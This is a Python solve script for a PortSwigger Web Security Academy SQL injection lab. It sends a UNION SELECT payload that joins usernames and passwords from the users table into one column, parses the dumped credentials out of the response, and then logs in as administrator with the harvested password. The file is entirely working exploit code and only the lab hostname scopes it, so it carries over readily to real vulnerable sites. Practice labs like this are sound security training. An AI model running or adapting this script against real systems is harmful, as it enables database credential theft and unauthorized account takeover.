#!/usr/bin/env python3
"""
Solve script for PortSwigger Lab: SQL injection UNION attack, retrieving multiple values in a single column.
Concatenates username and password into the single text column and logs in as administrator.
"""

import argparse
import re
import requests
import urllib3

urllib3.disable_warnings()


def dump_users(lab_host: str) -> list:
    payload = "' UNION SELECT NULL,username||'~'||password FROM users--"
    resp = requests.get(f"https://{lab_host}/filter", params={"category": payload}, verify=False)
    return re.findall(r'([a-zA-Z0-9_]+)~([a-zA-Z0-9_]+)', resp.text)


def login(lab_host: str, password: str) -> bool:
    s = requests.Session()
    r = s.get(f"https://{lab_host}/login", verify=False)
    csrf = re.search(r'name="csrf" value="([^"]+)"', r.text)
    csrf = csrf.group(1) if csrf else ""
    r = s.post(f"https://{lab_host}/login",
               data={"csrf": csrf, "username": "administrator", "password": password},
               verify=False, allow_redirects=True)
    return "Log out" in r.text


def main():
    parser = argparse.ArgumentParser(description="SQLi UNION attack — concatenate multiple values in single column")
    parser.add_argument("lab_host", help="Lab hostname (e.g. LAB-ID.web-security-academy.net)")
    args = parser.parse_args()

    users = dump_users(args.lab_host)
    for u, p in users:
        print(f"[+] {u} : {p}")

    admin_pass = next((p for u, p in users if u == "administrator"), None)
    if admin_pass and login(args.lab_host, admin_pass):
        print("[+] Logged in as administrator — lab solved.")
    else:
        print(f"[-] Login failed. Password: {admin_pass}")


if __name__ == "__main__":
    main()
